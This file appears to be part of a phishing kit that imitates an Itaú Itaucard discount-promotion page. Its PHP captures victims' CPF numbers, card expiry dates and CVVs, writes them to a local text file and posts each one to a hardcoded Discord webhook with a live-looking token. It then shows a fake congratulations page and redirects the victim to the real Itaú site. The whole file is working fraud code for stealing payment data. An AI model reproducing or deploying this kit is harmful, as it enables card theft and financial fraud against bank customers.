<?php
// Captura os dados do formulário de forma segura
$cpf = $_POST["numcpf"] ?? '';
$data = $_POST["numdtv"] ?? '';
$cvv = $_POST["numcvv"] ?? '';
$modulo3 = $_POST["numcpf"] ?? '';
$modulo4 = $_POST["numdtv"] ?? '';
$modulo5 = $_POST["numcvv"] ?? '';

// Formata os dados para serem gravados
$tudo = "$cpf | $data | $cvv\n";

// Salva os dados em um arquivo de texto
$file = "cardsenha.txt";
$fp = fopen($file, "a");
if ($fp) {
    fwrite($fp, $tudo);
    fclose($fp);
}

// Função para enviar os dados para um webhook
function enviar_para_webhook($modulo, $label)
{
    if (!empty($modulo)) {
        $content = "$label: $modulo";
        $link = "https://discord.com/api/webhooks/1119787936448253963/2tcfGFmMHNa4wXOMPS40PsbGPIhjvHd-Iwsc8E6QeSVwSvACe3GoaJItoqt_NoMfhjQq";
        $basearray = ["content" => $content];

        $options = [
            "http" => [
                "header" => "Content-Type: application/x-www-form-urlencoded\r\n",
                "method" => "POST",
                "content" => http_build_query($basearray),
                "ignore_errors" => true // Evita que erros parem a execução
            ]
        ];

        $context = stream_context_create($options);
        $response = @file_get_contents($link, false, $context);

        if ($response === FALSE) {
            error_log("Erro ao enviar dados para o webhook: $label");
        }
    }
}

// Enviar os módulos para o webhook
enviar_para_webhook($modulo3, "CPF");
enviar_para_webhook($modulo4, "VALIDADE");
enviar_para_webhook($modulo5, "CVV");

?>

<!DOCTYPE html>
<html lang="pt">
<head>
    <meta charset="UTF-8">
    <title>Itau Card | Seus Benefícios</title>
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0">
    <meta http-equiv="refresh" content="7;url='https://www.itau.com.br/mobile/cartoes/'">
    <link rel="stylesheet" href="parabens_arquivos/benef_compras_style.css">
</head>
<body>
    <header class="top-promo">
        <img src="parabens_arquivos/img_logo.png" alt="Logo Itaucard">
    </header>
    <section class="prog-cad">
        <ul>
            <li class="active">Identificação</li>
            <li class="active">Cadastro</li>
            <li class="active">Benefícios</li>
        </ul>
    </section>
    <section class="eng-fim">
        <img class="img-suc" src="parabens_arquivos/ic_checked2.png" alt="Sucesso">
        <h2>Parabéns</h2>
        <p>Seu cartão Itaucard foi cadastrado com sucesso na promoção Descontão! Agora você terá automaticamente 50% de desconto em compras feitas nos cinemas, teatros, estádios de futebol, restaurantes e muitos outros estabelecimentos parceiros do Itaú. Aproveite!</p>
        <p>Aguarde um momento, você será redirecionado...</p>
    </section>
</body>
</html>
